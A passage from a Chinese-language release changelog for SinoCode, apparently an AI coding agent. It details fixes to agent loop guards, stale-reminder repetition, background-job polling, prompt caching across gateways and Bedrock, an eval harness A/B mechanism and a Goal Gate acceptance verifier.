- `TaskTableLock`（`create_new` + 30s stale 接管 + 50ms×60 重试）：add/remove/toggle/update/
  set_channel 锁内重读再写（`with_table_lock`），tick 只加锁不重读（`with_table_lock_keep_state`，
  宿主循环每段开头已 `refresh_from_storage`）；`next_task_seq` 持久化 + 恢复取 max，杜绝跨进程 id 碰撞。
- 动态唤醒分段 60s → 20s（core `DYNAMIC_WAKE_SEGMENT_SECS` 与 CLI `MAX_WAKE_SEGMENT_SECS` 同步），
  短延迟任务最坏迟到从约 60s 降到约 20s。

#### 4｜提供商统一：custom_anthropic 全链路 + 移除 add_custom_provider

- core `create_provider_from_entry`：`"anthropic" | "custom_anthropic"` → 原生 Messages 协议（带测试）。
- GUI Settings：单一「已配置提供商」列表 + 单一「添加提供商」对话框（类型下拉含自定义 OpenAI 兼容 /
  自定义 Anthropic 兼容）；移除独立面板/内联表单与 `add_custom_provider` 命令（前端无残留调用，静态断言锁定）。
- Tauri `provider_type_for_name` / `fetch_provider_models`：`custom_anthropic` → `anthropic`（x-api-key 头）。

#### 5｜工具调用意图显示（CLI TUI / REPL + GUI）

- core `ensure_intent_in_schema` 已给所有工具注入 `intent` 必填字段；CLI `tool_intent::extract`
  （完整 JSON 只认对象 intent，流式半截按字面量扫描），TUI 卡片「意图：…」行（INTENT_CLIP=80，
  纳入卡片签名），REPL 行式输出；GUI `chatTransformers.toolIntentText` + `message-item` 渲染。带测试。

#### 6｜任务栏活动动画（Windows 原生 / macOS Dock / Linux Unity）

- `taskbar_activity.rs`：Windows `TBPF_INDETERMINATE` 系统滚动条；macOS/Linux 后台线程 0→100→0
  扫动（Send 断言测试钉住跨平台约束）；`set_taskbar_activity` 命令注册于 `lib.rs`；前端
  `useTaskbarActivity(agent.isRunning)` 接线 Layout；`check-wiring` taskbar-activity-animation 契约（minHits=2）。

#### 7｜FileTree 跨窗口打开项目

- `handleOpenFolder` 与历史项目共用 `openProjectAcrossWindows`（`launch_new_window` 三分支
  SAME_PROCESS/FOCUSED/LAUNCHED）；本实例项目根为空 → 本实例打开，否则走跨窗口，不覆盖当前项目；
  `rootPathRef` 与 `rootPath` 同步（useEffect）；mock-tauri 补 `launch_new_window` 真实形状。

#### 8｜scheduled-tasks SKILL：探测一次

- 创建后只复核一次 `list`，不再重复 `list`/`help`（避免被只读重读打转检测拦截）。

**验证**：`cargo check --workspace --all-targets` 通过；靶向回归全绿（core scheduler 40 /
session_title_ai 14 / custom_anthropic 1；cli tool_intent 8 / tui 441；gui taskbar_activity 3 /
first_iteration_boundary 1）；前端 `npm run typecheck` + `npm run test`（75 文件 757 用例通过）；
`preflight.ps1`：fmt / 宿主 clippy -D warnings / extension-wasm clippy / `metadata --locked` /
check / 接线契约 169 条 0 失败 / 零引用棘轮 28=28 / 文档链接 / 体积棘轮 / Linux cfg clippy+check
（含 extension-wasm）——11 项全绿（297s）。发布质量门另跑 `cargo test --workspace --lib --bins` + 前端全量。

## [1.0.643] — 2026-12-10

### 全面审查修复：路由推理连续超时计数不对称 + 软中断日志硬编码

#### 1｜路由推理分支 `consecutive_timeouts` 计数不对称（medium）

**根因**：`step_infer_with_provider` 在推理超时时递增 `consecutive_timeouts`（`step_infer.rs:973`）、
成功时重置（`:1207`）；但路由分支（`try_route_stream_inference` / `try_route_non_stream_inference`）
双超时后直接 `return Err`，从不递增，成功路径也从不重置。router 模式是 GUI/TUI 生产主路径，
导致该计数恒为 0。

**影响**：`auto_continue_output` 的「截断自动续写」预算守卫 `consecutive_timeouts < 3`
（`:622`、`:1214`）恒为真，3 次预算形同虚设；连续超时熔断（`>= 3` 终止循环）在路由模式下永不触发。

**修复**：路由分支非流式超时路径递增计数；路由分支成功路径重置计数，与 `step_infer_with_provider` 对称。

#### 2｜`take_source_soft_interrupt` 日志硬编码 source（low）

**根因**：debug 日志写死 `source=ManualCompact`，实际 source 是函数参数，传入其它来源时日志误导排障。

**修复**：日志改用 `{:?}` 打印真实 `source`。

#### 复核后判定「非 bug」的候选

- `session.rs` 分支摘要系统消息不持久化：`Session.messages` 契约是「只含原始对话消息」
  （`test_session_branch` 断言分支 `messages().len() == 2`），摘要按设计是运行时临时锚点，不并入。
- `step_decide.rs` `u32::try_from(input).unwrap_or(u32::MAX)`：事件字段 `prompt_tokens` 为 `Option<u32>`，
  协议固有约束，42.9 亿 token 现实不可能出现，属理论边界。

**验证**：`cargo fmt --check`、`cargo clippy -p sinocode-core --all-targets -D warnings`、
`cargo test -p sinocode-core --lib`（2721 passed）、`cargo test --workspace`（全绿）、
`check-wiring.ps1`（168 条契约全满足）均通过。

## [1.0.642] — 2026-12-09

### 重复文本三处根因修复（检查点记忆 / 后台作业轮询 / 折叠摘要）+ CI 平台 cfg 死代码与上传前预检

#### 1｜检查点记忆改为「内容变化才投递一次」（21:20 起「The checkpoint memory is stale」复读）

**根因**：`step_prompt` 的 Tier3 动态后缀在**每一轮**都调用
`CheckpointManager::build_rebuild_context()`，把压缩时刻写下的检查点摘要重新塞给模型。
摘要文本逐轮不变，模型据此把「检查点记忆是陈旧的」当成每轮都要处理的待办，
在一次会话里连续复读同一句话（2026-12-09 20:57 会话，21:20 起大面积出现）。

**修复**：

- 新增瞬态字段 `last_injected_checkpoint_fingerprint`：按检查点全文指纹去重，
  同一内容只投递一次；检查点内容变化时（再次压缩写入新摘要）才重新投递一次。
- 投递时附带口径说明：「以上『会话检查点』是压缩时刻写入的历史摘要，不是当前状态；
  与工具实测冲突时一律以工具输出为准，不要为核对本摘要而重复执行工具。」
- `clear_checkpoint`（run_loop / run_single 两条路径）同步重置指纹，清理后仍可再次投递。

#### 2｜`job_output` 跨迭代轮询去重（同一条作业结果被当成新输出反复回灌）

**根因**：`job_output` 渲染串含 `已运行={Ns}`，每次轮询秒数不同；`finalize_tool_call`
的重复签名窗口没有把 `job_output` 计入。等一个后台作业期间模型轮询 105 次，
每次都把只差运行秒数的全文结果重新写回上下文，形成「结果永远有新变化」的假象，
并连带触发上一版的守卫/收敛提示。

**修复**：

- `normalize_poll_volatile` 把 `已运行约 N` / `已运行=N` 的秒数归一为占位符，
  再参与指纹比较。
- `finalize_tool_call` 为 `job_output` 增加按 `job:{id}` 的跨迭代去重状态：
  输出未变时抑制回灌（运行中 / 已退出两种措辞分别说明现状），输出变化或首次读取
  照常放行；抑制文本**不**写「立即结束本轮回复」——后台作业阻塞属性为 false，
  诱导模型收尾会让 `settle_all_async_tools` 放弃监视仍在运行的作业。

#### 3｜折叠摘要不再把「过期元评论」当实质进展写进锚定摘要

**根因**：压缩折叠（collapse）选 `[本区间末尾进展]` 时只要求
`is_substantive_progress`（≥200 字，或含结论词，或含 `file:line`）。模型关于
「检查点记忆是陈旧的」的元评论恰好含 conclusion 词，被当作实质进展写入锚定摘要；
锚定摘要在后续压缩中逐字节冻结，于是这条过期评论被永久复读（该会话共 77 条
相关助手消息、27 种变体）。

**修复**：

- 新增 `is_stale_memory_claim` 判定（英文 `checkpoint` + `stale`；中文
  「检查点」+ 过期/陈旧/过时），只用于**排除**：`collect_findings`、首/末条
  助手消息选择、`[本区间末尾进展]` 兜底搜索都跳过这类行；不删除任何历史，
  不改变消息内容与序列化字节。
- 回归测试覆盖检测函数与「折叠摘要不重植过期评论」。

**验证**：`cargo fmt --all -- --check` 通过；`cargo clippy -p sinocode-core
--all-targets -- -D warnings` 零告警；`cargo test -p sinocode-core --lib`
2721 passed / 0 failed；新增 4 条回归测试（检查点只投递一次、`job_output`
轮询去重、过期评论检测、折叠摘要排除）全部通过。

### CI 平台 cfg 死代码 + 上传前预检

#### `Clippy` / `Feature Combos（extension-wasm）` 双红：`CommandInvocation::CmdRaw` 只在 Windows 构造

**根因**：`crates/sinocode-tools/src/executor/search_shell.rs` 把 `CmdRaw` 变体声明在所有平台，
但只有 `command_invocation` 的 `#[cfg(windows)]` 分支会构造它。本机（Windows）编译看得见构造点，
`cargo clippy ... -- -D warnings` 全绿；GitHub runner（Linux）不编译 `cfg(windows)` 分支，
该变体成为「never constructed」，在 `-D warnings` 下直接 error。两个 job 同根因。
同一轮构建还暴露 `sinocode-tools` 已不再引用 `sinocode-models`（`cargo::unused_dependencies`）。

**修复**：

- `CommandInvocation::CmdRaw` 及其 match 分支用 `#[cfg(windows)]` 收口，非 Windows 只保留
  `Shell` 一种构造方式；`into_argv` 在非 Windows 显式消费形参，调用点签名保持不变。
- 移除 `crates/sinocode-tools/Cargo.toml` 中已无引用的 `sinocode-models` 依赖，
  `Cargo.lock` 同步收敛。

**证据**：WSL Ubuntu 上先复现原错误（`variant CmdRaw is never constructed`），
修复后 `CARGO_TARGET_DIR=target-linux-wsl cargo clippy --workspace --all-targets
--exclude sinocode-gui -- -D warnings` 全 workspace 零 warning 通过。

**防回归**：

- 新增 `scripts/preflight.ps1`：按 CI 命令矩阵复刻 clippy（`-D warnings`、extension-wasm
  组合）、`cargo metadata --locked`、接线/文档/体积棘轮，并用 WSL 在 Linux cfg 上重跑同一批
  clippy；WSL 缺失直接失败（`-SkipLinux` 为无 WSL 机器的逃生阀）。
- `publish.ps1` 质量门改为调用该预检（旧门不带 `-D warnings`，warning 永不阻断）；
  `AGENTS.md` §2、`CONTRIBUTING.md`、`DEVELOPMENT.md` 同步为「推送前必跑」。

## [1.0.641] — 2026-12-09

### 守卫提示一次性投递 + 后台作业轮询豁免 + 提示词去重 + 缓存命中率根因定位 + 离线 harness 变体 + Goal Gate 验收器

#### 1｜守卫提示从「历史」改为「当轮一次性投递」（复读事故）

**根因**：2026-12-09 09:10–09:22 会话里，模型在 09:17:59–09:22:34 之间把
「系统提醒是陈旧的」复读了 25 次。四条行为守卫（只读打转 churn、低产出收敛、
首次落笔停滞、重复调用自纠偏）都用 `messages.push(ChatMessage::system(..))`
把提示**永久写进历史**：提示描述的是"当时"的计数（「已连续约 612 秒、18 轮只读，
尚未修改任何文件」），编辑成功之后断言已过期，但文本仍在每一轮请求里；模型
每轮先花一整轮反驳它，再干活。

**修复**：

- 新增 `AgentLoop::push_guard_nudge` / `clear_guard_nudges` + 瞬态字段
  `pending_guard_nudges`：守卫写入待投递队列，`step_prompt` 组装 Tier3 动态
  后缀时 drain，**只投递一轮**，不落历史。
- 同一族提示按「数字归一后的指纹」（`guard_nudge_fingerprint`）在一次 run 内
  只投递一次：阈值是持续区间，秒数/轮数逐轮变化，按原文去重等于定时复读。
- 出现成功写操作（`task_mutation_observed`）时清空待投递队列与指纹，并把
  低产出计数/阶段归零 —— 此前的计数只在"非低产出轮"重置，编辑成功后仍带着
  编辑前的旧计数继续累加，会在真正推进之后继续判"尚未修改任何文件"。

#### 2｜后台作业轮询不再被当成"只读空转"

**根因**：`job_list` / `job_output` 注册为 `RiskLevel::Low`（只读），但不在
`is_wait_polling_tool` 名单里。等一个 75 秒的 `cargo test` 时模型轮询 20+ 轮，
每轮都计入低产出与只读打转，触发上面那批发过期提示；`.sinocode/background/bg-N.log`
的官方轮询读取也只豁免了 churn、没豁免低产出。

**修复**：`is_wait_polling_tool` 增加 `job_list` / `job_output` / `job_status`；
低产出判定把"本批全是读后台日志"也视为等待轮询；`finalize_tool_call` 不再把
`job_*` 调用写进重复签名窗口（保留 `read_tool_result` / `check_command` 计数——
它们轮询不存在的批次仍是病态循环）。全量重建/编译等待仍由后台 deadline 与
总超时兜底。

**配套的可观测性修复**（同一会话里另外两处空转）：

- 后台启动回执改口：首选 `job_output(id)`（可分页、带退出码），`read_file`
  日志降为兜底；命令含 `|` 时追加告警——`cargo test 2>&1 | tail -40` 的 stdout
  被管道进程吃掉，**进程退出前日志只有表头**，原回执却写着"实时追加"，模型据此
  空轮询了 6 轮。`run_command` 指南同步补两条：后台命令别接 tail/head；
  同一 target 不要并发跑两个 cargo（实测互抢 build lock）。
- Git 快照标题去掉“可能已过时”的自我否定措辞（改为“补充信息；有冲突时以工具
  实测为准”），避免模型每轮把「过时/stale」当成需要处理的任务。

#### 3｜提示词去重与大模型减负

- `DEFAULT_SYSTEM_PROMPT`：删除与「Working principles」重复的 `## Save tokens`
  整段（失败的分类处理并入原则 7），压缩原则 1/2/5/6 的长句；保留全部被回归
  测试钉住的契约（`shall I`、`never retry unchanged`、`Tool-use iron rules`、
  总结三要素等）。
- `<tool_usage_guidelines>`：只有 guidelines、没有 snippet 的工具
  （`run_command` / `todo_write`）此前**没有工具名头**，bullet 被挂到上一个
  工具名下（`run_command` 的「删除/移动前先 search_files」被读成 read_file 的
  指南）。已补 `**name**:` 头并加回归测试。
- `edit_file` schema：`edits[]` 与顶层单编辑字段的重复长描述压回短句，
  重复描述不再各占一份 token。
- 量测（`cargo test -p sinocode-core --test token_diagnostic -- --nocapture`）：
  greeting 基线本地估算 **8681 → 8485** token（静态 4965→4833、工具 3202→3138）。
  静态段 +153 来自本次新增的两条 `run_command` 指南（后台命令别接 tail/head、
  同一 target 不要并发跑两个 cargo），去重/压缩净减约 350，合计 -196。

#### 4｜输入缓存命中率 49% 的根因：网关路由组 `routing: rotate`

**结论**：不是提示词前缀抖动。magpie 的 `auto/hy4flash-free` 组配置为
`routing: rotate`，相邻请求轮流落到 `workbuddy` / `workbuddy-ai` /
`opencode-zen-free`（各自独立缓存命名空间）；trace 里该类请求恒为
`affinity.kept=null, why="new-turn"`。受控探针：同前缀 4 次请求，rotate 组
`cached_tokens` 恒为 0；单成员 `workbuddy/hy4flash-free` 命中 99.7%，
`order` 组 `agnes-3.0-flash` 命中 99.9%。`prompt_cache_key` 在 magpie 上不参与
会话识别（它认 `x-session-id` 等头），故 v1.0.638/1.0.640 的路由键优化对
本地网关的 rotate 组无效。

**修复建议/验证方法**：把该组 routing 改为 `order`，或在 SinoCode 里直接指定
组内单成员模型（`magpie/workbuddy/hy4flash-free`）。完整证据、逐日命中率、
零命中聚类与服务端逐请求账本见 `docs/cache-hit-rate-audit-2026-12-09.md`。

#### 5｜离线评估可做 harness 开/关 A/B（`EvalCase.harness`）

**问题**：`ScriptedProvider` 按轮次返回脚本、**不读 `ChatRequest`**，所以提示词 /
Skills 元数据的改动在离线评估里完全不可观测，此前也没有任何机制给同一用例叠加
"harness 开"与"harness 关"再比对结果——想验证一条守卫/提示改动是否真的改变行为，
只能靠人工看真实会话。

**实现**：

- `EvalCase` 新增 `#[serde(default)] harness: Option<HarnessVariant>`；
  `HarnessVariant { package_dir: Option<String>, deny_tools: Vec<String> }`
  描述"叠加什么"：一个可跟踪的插件包目录 + 一份进程内工具拒绝名单。
- `runner.rs::apply_harness_variant` 在 `agent.run(prompt)` **之前**装配：
  `package_dir` 经 `PluginCompatLayer` 显式 `load_hooks` / `load_skills` 注入
  `HookManager` 与 Skills 摘要；`deny_tools` 注册为进程内 `sdk::Extension`
  （PreToolUse 返回 `Deny`）；最后 `set_hook_manager` 交给 `AgentLoop`。
  退回自动发现不行——普通插件扫描只认 `.sinocode` / `.claude`（都在
  `.gitignore` 内），被跟踪的包永远加载不到，故必须显式走 `PluginCompatLayer`。
- 新增被跟踪的 `plugins/harness/` 插件包（`.claude-plugin/plugin.json` +
  `hooks/hooks.json` 的 `PreToolUse` → `echo deny` + 一个 Skill），供离线用例
  引用而不依赖本机私有目录。
- `PluginRuntime::skill_metadata_summary` 的三层降级逻辑抽成纯函数
  `render_skill_metadata_summary(&[Skill])`，供 runner 直接复用（不构造整个
  `PluginRuntime`）。
- `SkillMetadata.disable_model_invocation` 补 `alias = "disable-model-invocation"`，
  让连字符键（Claude 生态常见写法）也能解析。

**验证**：`crates/sinocode-evals/tests/harness.rs` 新增 A/B 契约
`harness_variant_flips_same_case_outcome`：同一条 case 跑两遍，基线
`tool_failures == 0` 且文件存在，变体（插件包 + `deny_tools`）`tool_failures == 1`
且文件不存在，断言两者失败数不等——这就是"开/关 harness 结果确实不同"。
`harness_variant_deny_tools_alone_is_effective` 单独覆盖不依赖 shell 的进程内
拒绝路径。注意 PreToolUse 拒绝**不会**让工具从 `tool_sequence` 消失（拒绝发生在
`ToolCallStarted` 之后），所以断言落在失败计数/文件状态上。

#### 6｜Goal Gate 验收器（`AcceptanceSpec`）

**根因**：`last_verification_failed` 只覆盖 `is_verification_command` 白名单里的
构建/测试/lint 命令（`heuristics.rs`）。宿主显式声明的验收命令（如
`node scripts/check.js`）不在白名单里，跑完也不会被 Goal Gate 消费；文件级验收
则完全没有确定性判据。结果是「改了文件 / 跑了自定义检查却宣布完成」只能靠 LLM
judge，而 judge 可被关闭、也会误判。

**实现**：

- 新增 `AcceptanceSpec { commands, files }` 与
  `AcceptanceFile { path, exists, content_contains }`（`goal_evaluator.rs`），
  供给方为 `GoalCondition.acceptance` 与 `EvalCase.acceptance`。刻意**不**进入
  `create_goal` 的模型可见参数（token 预算），因此也无法随 `create_goal` 历史
  恢复——权威来源是 `AgentLoop` 运行时字段与宿主 setter。
- `goal_gate_check` 在启发式返回 `Completed` 后、`should_judge_stop` / LLM judge
  **之前**执行验收：文件断言相对 `project_root` 直接读盘；命令经
  `executor.execute("run_command", ...)` 执行，以 `details.exit_code` 判定。
  **不复用** `record_verification_outcome` 的白名单——宿主声明的命令可能是
  白名单外的脚本，走白名单会被静默忽略，验收形同虚设。
- 验收失败复用 `record_summary_gate_block` + `gate_block_repeat_without_progress`
  闩锁：模型补做工作后会被重新拦；无新工作则放行，避免环境性失败（缺依赖等）
  把模型锁成死循环。hint 点名失败命令/退出码与文件期望，并要求通过验收后再
  输出总结。
- **只以退出码判定通过**（`classify_acceptance_command`）：`run_command` 非 0
  退出仍返回 `success: true`，退出码只在 `details.exit_code`，因此不能用
  `success` 当验收结论。被转入后台（`background: true` / 无退出码）、审批被拒
  （`RequiresApproval` / `PermissionDenied`）与执行器报错都判「无法确认」而非
  通过或失败：hint 单独提示「这不是模型可自行修复的失败」，且**不**置位
  `last_verification_failed`——该标记只代表「命令确实跑了并以非 0 退出」，否则
  下一轮启发式会误报构建/测试失败。命令全部通过时反向清掉陈旧标记。
- `acceptance_spec` 生命周期跟宿主：`/goal clear` 只清用户目标条件，不撤销宿主
  注入的验收（需显式 `set_acceptance_spec(None)`）。
- 验收调用不写消息历史、不进 `tool_sequence`：`ToolExecutor::execute` 本身不发
  工具事件，与模型调用工具相互独立。

**验证**：core 新增 `acceptance_file_gate_blocks_then_latch_releases_after_fix`、
`acceptance_command_failure_blocks_without_recording_tool_call`、
`test_acceptance_command_classification_uses_exit_code`（覆盖退出码 0/非 0、
转后台、审批被拒、权限拒绝、无退出码报错六种归类）；evals 新增
`acceptance_gate_blocks_completion_until_file_verifier_passes`（脚本写
`wrong.txt`、验收要求 `expected.txt` → 模型被拦后请求第 3 轮，脚本耗尽，终态
Error）与对照组 `acceptance_gate_passes_when_verifier_is_satisfied`（写
`expected.txt` → Done）。接线契约 `goal-gate-acceptance-run`（`minHits=2`）与
`goal-gate-acceptance-supply`（`minFiles=2`）防调用点/供给方被删。

#### 验证

`cargo check --workspace --all-targets` / `cargo clippy --workspace --all-targets
-- -D warnings` / `cargo test --workspace --no-fail-fast` / `cargo test -p
sinocode-core --lib agent::`（715 passed）/ `cargo test -p sinocode-tools --lib
registry::`（38 passed，全 crate 814 passed）/ `cargo test -p sinocode-core --test
token_diagnostic` / `cargo test -p sinocode-tools --test mcp_conformance` /
`cargo metadata --locked` / `cargo fmt --all -- --check` /
`pwsh ./scripts/check-wiring.ps1`（168 契约 + 4 发布链，零引用 28/28）/
`pwsh ./scripts/check-docs.ps1` 全绿。

离线 harness 变体（第 5 项）另跑：`cargo check -p sinocode-evals --all-targets` /
`cargo test -p sinocode-evals`（8 harness + 27 lib）/ `cargo clippy -p
sinocode-evals -p sinocode-plugins --all-targets -- -D warnings` /
`cargo test -p sinocode-plugins --lib skills`（11 passed）/ `--lib runtime::`
（31 passed）/ `pwsh ./scripts/check-wiring.ps1`（168 契约，新增
`eval-harness-variant-wired` / `eval-harness-package-load` 与
`goal-gate-acceptance-run` / `goal-gate-acceptance-supply` 四条防接线被删）。

---

## [1.0.640] — 2026-12-08

### Bedrock 缓存断点按模型族取舍 + 源码体积闸门放宽到 9000 行

#### 1｜`cachePoint` 字段按模型族取舍（修复上一版遗留）

上一版（`875682b3`）修正了历史断点的**位置**，但仍无条件往 `system` /
`toolConfig.tools` / `messages` 三处各插一个断点。AWS 文档「Supported models,
Regions, and explicit caching limits」明确这三处**不是所有模型都接受**：

| 模型族 | system | messages | tools |
| --- | --- | --- | --- |
| Claude（含推理配置文件 / ARN） | ✓ | ✓ | ✓ |
| Amazon Nova | ✓ | ✓ | ✗ |
| Amazon Ergo | ✓ | ✗ | ✓ |
| OpenAI GPT | ✗ | ✗ | ✗（Converse 不支持显式缓存） |

对 Nova / Ergo / GPT 插错字段 → ValidationException 400 → 现有「剥离断点重试 +
6h 冷却」兜底会把**整条链路**的缓存剥光，这些模型依旧结构性 0 命中，还每 6h
白付一次注定失败的往返。

修复：新增 `CachePointFields::for_model`（用包含匹配，兼容裸模型 id / 跨区推理
配置文件 / ARN），`converse_body(request, model)` 按模型族只插被接受的字段；
一个都不支持（OpenAI GPT）时请求体里根本不出现 `cachePoint`。未识别模型保持
Claude 口径（最宽），真不支持时仍由 400 剥离兜底，行为与修复前一致。

验证：新增 4 条单测（模型族判定含 ARN / 推理配置文件、Nova 无 tools 断点、
Ergo 无 messages 断点、GPT 零断点），`cargo test -p sinocode-models --lib bedrock`
13 passed。

#### 2｜源码体积闸门：测试文件 8000 → 9000 行，普通源码 7500 → 9000 行

`part2.rs` 达 7967 行，离 8000 上限只剩 33 行；`f8822f76` 刚拆出的空间又被新
用例吃掉，发布随时会被闸门拦下。按维护者要求把统一上限提到 9000：
`check-file-sizes.ps1` 的 `default_max_lines` / `test_max_lines` 与
`file-size-baseline.json` 同步改为 9000。

**已拆分过的大文件仍保留各自更严的棘轮值**（如 `gui/src/components/Settings.tsx`
5378）——棘轮只收紧不放松，避免拆分成果被上限放宽顺手抹掉。

### 修复「后端还在跑、停止按钮却消失」：非终态不得发 `AgentStreamEvent::Error`

#### 现象

用户报告：SinoCode 仍在持续执行（界面上的工具调用一条条在加），但输入框右侧
（图片上传按钮右边）的「终止LLM执行」按钮**不见了**，无法中止，只能强杀进程。

#### 根因（两层，缺一不可）

1. **后端把可恢复事件当成了 `Error`**：`AgentStreamEvent::Error` 的语义是
   「本轮终止」，但以下三处发完 `Error` 后会**继续下一轮**：
   - `step_infer.rs` 单次推理超时（未达 3 次上限）→ 回到 BuildingPrompt 重试；
   - `step_decide.rs` 工具名全无效（可恢复）→ 注入强纠正后继续；
   - `run_loop.rs` 工具阶段兜底超时 → 补发 dangling 结束事件后继续。
   （v1.0.639 的后台看护 kill 分支同样发 `Error`，已在 `0cc81228` 改为普通
   `AsyncToolOutcome::failure`；本次补齐剩下三处。）
2. **前端把任何 `error` 当终态**：`useAgent.ts` 的 `case "error"` 会
   `setIsRunning(false)` 并写死 `interruptReason`，而停止按钮只在 `isRunning`
   时渲染（`ChatPanel.tsx`），于是按钮消失、spinner 停转，后端却仍在迭代。

2026-12-08 21:2x 会话实证（`session_202612081919315410001`）：看护 kill 后台
`publish.ps1` 发了 `Error`，此后 loop 又跑了 20+ 轮工具调用（事件序列里
`Error` 之后紧跟 `System`/`ToolExecuted`/`IterationProgress`），用户全程无停止
按钮可用。

#### 修复

- 上述三处非终态路径改发 `AgentStreamEvent::Warning`（前端黄字提示，不改变
  运行态），并就地写明「只有真正结束任务的分支才允许发 `Error`」；
- 前端兜底：`inference_start` 到达时用 `shouldResumeRunning(isRunning, manualStop)`
  把运行态同步回 true——后端每一轮推理都会发该事件，因此「先 error、后继续」
  时按钮会自动回来；用户点过停止（`manualStop`）则不得被迟到事件复活，
  避免 spinner 永久挂住。

#### 验证

- `test_all_invalid_tool_aggregates_did_you_mean` 断言改为 `Warning`
  （若有人改回 `Error` 该用例立刻失败）；
- 新增 `gui/src/utils/agentRunningState.test.ts`：非终态 error 后恢复运行态、
  运行中保持幂等、手工停止后不复活；
- `cargo test -p sinocode-core --lib all_invalid_tool_aggregates`、
  `cargo clippy -p sinocode-core --all-targets -- -D warnings`、
  `cd gui && npm run typecheck` 全绿。

### 流式空闲超时：第一次自愈不再全程静默，改发中性提示

#### 现象（2026-12-08 19:59 会话实证）

`session_202612081919315410001` 首轮从 19:59:15 发出请求到 20:06:28 才收到任何
反馈，中间 **6 分 53 秒**界面上只有「思考中」：先等 72 秒才拿到响应头，随后
360 秒零字节，最后由 `collect_stream` 的连续 idle 超时终止，用户只看到一条
「流式响应连续空闲超时，已终止本轮收集…」的黄字。事后 `usage/2026-12-08.jsonl`
里连该次请求的记录都没有（流被掐断，末帧 usage 从未到达）。

#### 根因

`stream_inference.rs` 的 idle 分支把「第一次超时」设计成**完全静默**（只写
`warn!` 日志，注释口径是「自愈不打扰用户」）。但 idle 超时并不重连，只是对
同一条流重新计时；上游真挂死时，静默等待对用户表现为「界面卡死」，
既不知道上游已无响应，也不知道还要等多久、什么时候会自动放弃。

#### 修复

- 第一次 idle 超时改发 `AgentStreamEvent::System`（前端灰色信息框，**非**警告色，
  与「已保存」等系统回执同口径），文案由纯函数 `idle_timeout_soft_notice(secs)`
  生成，含超时秒数、还会再等多久、以及「仍无响应会自动中止」；
- 终态仍是原 `Warning`（「已终止本轮收集…」）与 `finish_reason=stream_idle_timeout`
  哨兵，截断判定/续写链路不变；
- 等待总时长不变（首次窗口 + 1 次重试窗口，各 `stream_idle_timeout_secs`），
  本次只补可见性，不改变「慢首 token 仍可能自愈」的既有语义。

#### 验证

- 新增 `idle_timeout_first_is_soft_notice_second_terminates`：用
  `futures::stream::pending()` 模拟「连接在、零字节」，断言首次超时发
  `System`（文案含秒数）、终止前不得出现任何 `Warning`、第二次超时才发警告
  且 `finish_reason=stream_idle_timeout`；
- `check-wiring.ps1` 新增契约 `stream-idle-soft-notice`，防止提示被重构删回静默。

### 输入缓存命中率专项（第三轮）：探测降级、路由粘性与 Bedrock 显式断点

v1.0.639 曾把「流式 400 探测连带禁用 `stream_options` 与 `prompt_cache_key`」
记为「触发条件窄、暂缓」。复核后推翻该结论：v1.0.638 刚把「网关首次带上会话
路由键」当成本轮最高收益，而这个探测结构会在特定网关上把它**原地清零**，
属于必须先修的口径缺陷，而不是可以等等的小概率。

#### 1｜流式 400 探测逐字段独立降级（最高优先）

`chat_stream` 此前对 400 的处理是「把 `stream_options` 和 `prompt_cache_key`
一起剥掉重试，成功就两个一起永久禁用」。只要网关拒绝的其实是 `stream_options`
（白名单 host 回归、或用户给聚合网关开了 `compat.stream_options=on`），会话稳定
路由键就会被连带误杀——此后本进程中该 provider 的所有会话都不再携带
`prompt_cache_key`，同会话请求散列到不同缓存区。

修复：抽出 `send_with_optional_field_probe`，由 `chat()` 与 `chat_stream()`
共用。每次探测**只让一个字段缺席**，其余原样；只有「去掉该字段后重试成功」才
禁用该字段，失败立即恢复再试下一个。顺序由错误文案点名优先（匹配
`stream_options` / `include_usage` / `prompt_cache_key` 等），匹配不到则先放弃
只影响用量统计的 `stream_options`。全部探测失败时不禁用任何字段、上抛**原始**
400，避免把上下文超长这类无关错误误归因到可选字段。

#### 2｜探测降级从「永久 bool」改为 6h 冷却

原先两个 `AtomicBool` 一旦置 false 就永久停发，网关哪天升级支持也恢复不了，
长驻 GUI 进程里等于永久丢能力。改为记录「冷却截止时刻」：冷却期内停发，过期后
自动放行一次重新探测。代价是最多每 6h 多一次 400 往返。

#### 3｜账本区分「未上报缓存字段」与「真的 0 命中」

此前 `Usage.cache_read_input_tokens == 0` 无法区分「网关没返回缓存字段」与
「确实一次都没命中」，审计里 43% 的零命中请求可能混有观测盲区。现在
`Usage.cache_fields_reported`（OpenAI 看 `prompt_tokens_details` /
`prompt_cache_hit_tokens` 是否出现，出现即视为已上报，哪怕值为 0）随
`cache_reported` 落 `~/.sinocode/usage` JSONL；`log_cache_hit` 在未上报时打
`n/a` 而不是 `0.0%`。旧记录缺该字段读回为 `None`（未知），不默认成已上报。

#### 4｜前缀字节不变量回归（请求体级）

新增两条比 `cache_tracker` 在线诊断更硬的闸门：
- OpenAI `build_request_body`：同会话连续两轮，第二轮的 `messages` 必须以第一轮
  为逐字节前缀，且两个可选字段的携带口径跨轮一致；
- Anthropic 发送链路：跨轮时除「当轮末条（承载动态后缀）」外，历史消息**内容**
  必须逐条一致，中段运行时 system 不得留在历史里。

#### 5｜压缩摘要请求共用会话路由键

`compact_with_llm` 的 `ChatRequest.prompt_cache_key` 此前恒为 `None`。改为取
`cache_tracker::session_cache_key`（新增的唯一格式化点，`AgentLoop` 主路径同步
改用它，避免两处 `format!` 漂移）。这不是为了复用前缀（summarizer 的 system 与
主会话不同），而是让同会话的辅助请求落到同一缓存区。

#### 6｜会话级路由粘性：不再按每轮输入复杂度切模型

`route_default` 每轮按用户输入的复杂度在 `simple/medium/complex/exploration`
之间选模型。只要这几档不是同一个模型，每次切换就换一个 provider 缓存命名空间，
该轮输入 100% miss——一个「简单→复杂→简单」交替的会话命中率可以接近 0。

修复：`ModelRouter` 增加会话级粘性 `sticky_route` 与 `route_for_session()`
（`route()` 语义保持不变）。`route_and_chat` / `route_and_chat_stream` 与
`step_infer` / `step_prompt` 统一走粘性版本：一旦本会话选定模型，后续轮次沿用，
直到用户**显式**换模型、目标模型不可解析、提供商进入冷却、故障恢复
（`set_auto_recovery_override`）或配置变更（`set_router_config`）主动清除。
「显示的当前模型」与「实际请求的模型」因此在两条路径上始终一致。

#### 7｜Bedrock Converse 补显式 `cachePoint`（结构性 0 → 可缓存）

Converse 的提示缓存是**显式**的：请求体不插 `{"cachePoint":{"type":"default"}}`
就完全不走缓存——Bedrock 路径此前命中率结构性为 0（usage 层早已在解析
`cacheReadInputTokens`，只差发送侧）。

修复：抽出 `converse_body`（`chat`/`chat_stream` 共用，断点位置不能分叉），在
